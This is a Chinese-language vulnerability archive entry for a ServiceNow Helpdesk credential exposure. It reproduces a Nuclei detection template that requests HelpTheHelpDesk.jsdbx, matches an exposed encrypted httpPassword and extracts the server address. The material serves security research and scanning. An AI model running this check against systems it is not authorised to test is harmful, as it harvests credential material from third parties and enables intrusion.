---
title: 'servicenow-helpdesk-credential: ServiceNow Helpdesk Credential Exposure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ServiceNow Helpdesk
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/servicenow-helpdesk-credential.yaml
biupoc_url: https://poc.biu.life/ti/BCjwWVeCLMxuUvYsYbIo2-qWMr_A4oK3YP8aW4ZjBzfLVDZLCVEvtlGlXJXEiqIBPMWZgoHyAksZAjAgTroofpl3t1tKjtglrD5Kt4nD
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/3366
- https://www.servicenow.com/community/servicenow-ai-platform-articles/help-the-help-desk-security-issue-was-exposing-soap-credentials/ta-p/2319191
- https://entro.security/blog/leaking-tickets-secrets-exposure-in-servicenow-part-1/
- https://entro.security/blog/leaking-tickets-secrets-exposure-in-servicenow-part-2/
---

# servicenow-helpdesk-credential: ServiceNow Helpdesk Credential Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BCjwWVeCLMxuUvYsYbIo2-qWMr_A4oK3YP8aW4ZjBzfLVDZLCVEvtlGlXJXEiqIBPMWZgoHyAksZAjAgTroofpl3t1tKjtglrD5Kt4nD) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ServiceNow Helpdesk
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Detection of exposed credentials in help the help desk JS file.

## PoC

```yaml
id: servicenow-helpdesk-credential

info:
  name: ServiceNow Helpdesk Credential Exposure
  author: ok_bye_now
  severity: high
  description: Detection of exposed credentials in help the help desk JS file.
  reference:
    - https://jordanpotti.com/2021/02/21/ServiceNow-HelpTheHelpDeskAndTheHackers/
  metadata:
    max-request: 1
  tags: servicenow,exposure,vuln

http:
  - method: GET
    path:
      - "{{RootURL}}/HelpTheHelpDesk.jsdbx"

    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        words:
          - 'var httpPassword = "encrypt:'

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        group: 1
        regex:
          - 'var server = "([a-z:/0-9.-]+)"'
# digest: 4a0a00473045022026d7dfbf3ed9c29f87b8e9f5bf82870b12a0754b25dc4aa5796ce8679bfb2bad022100a688e326fa1d9aac0b434ad6ca41665396637e7ed5434107ae8b542c159bc0b5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_servicenow-helpdesk-credential-servicenow-helpdesk-credential-exposure.yaml`](../../pocs/2025/2025_servicenow-helpdesk-credential-servicenow-helpdesk-credential-exposure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/servicenow-helpdesk-credential.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/3366
- https://www.servicenow.com/community/servicenow-ai-platform-articles/help-the-help-desk-security-issue-was-exposing-soap-credentials/ta-p/2319191
- https://entro.security/blog/leaking-tickets-secrets-exposure-in-servicenow-part-1/
- https://entro.security/blog/leaking-tickets-secrets-exposure-in-servicenow-part-2/
